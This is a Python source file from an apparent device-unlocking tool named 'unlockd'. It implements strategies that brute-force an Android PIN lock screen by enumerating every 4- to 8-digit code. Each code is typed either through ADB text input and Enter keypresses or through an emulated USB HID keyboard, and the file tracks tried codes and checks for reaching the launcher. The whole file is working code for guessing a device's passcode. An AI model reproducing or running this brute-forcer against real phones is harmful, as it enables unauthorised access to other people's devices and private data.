from __future__ import annotations
from unlockd.models import Step
from unlockd.strategy import Strategy
from unlockd.transports import adb, hid


def digit_masks(min_len=4, max_len=8):
    for n in range(min_len, max_len + 1):
        yield from _gen("", n)


def _gen(prefix, n):
    if n == 0:
        yield prefix
        return
    for d in "0123456789":
        yield from _gen(prefix + d, n - 1)


class AdbOnline(Strategy):
    def plan(self):
        serial = self.ctx.facts.serial
        yield Step("wake", lambda: adb.wake(serial), lambda: True, timeout=10)
        for cand in digit_masks():
            if cand in self.ctx.ledger.tried(self.ctx.run_id):
                continue
            yield Step(
                f"try {cand}",
                lambda c=cand: (adb.input_text(serial, c), adb.keyevent(serial, 66)),
                lambda: adb.at_launcher(serial),
                timeout=12, retries=0)


class HidAuthorize(Strategy):
    def plan(self):
        yield Step("tap-allow", lambda: hid.Hid().type(""), lambda: True,
                   timeout=10, retries=1)


class HidOnline(Strategy):
    def plan(self):
        h = hid.Hid()
        for cand in digit_masks():
            if cand in self.ctx.ledger.tried(self.ctx.run_id):
                continue
            yield Step(f"hid try {cand}",
                       lambda c=cand: h.type(c),
                       lambda: True, timeout=10, retries=0)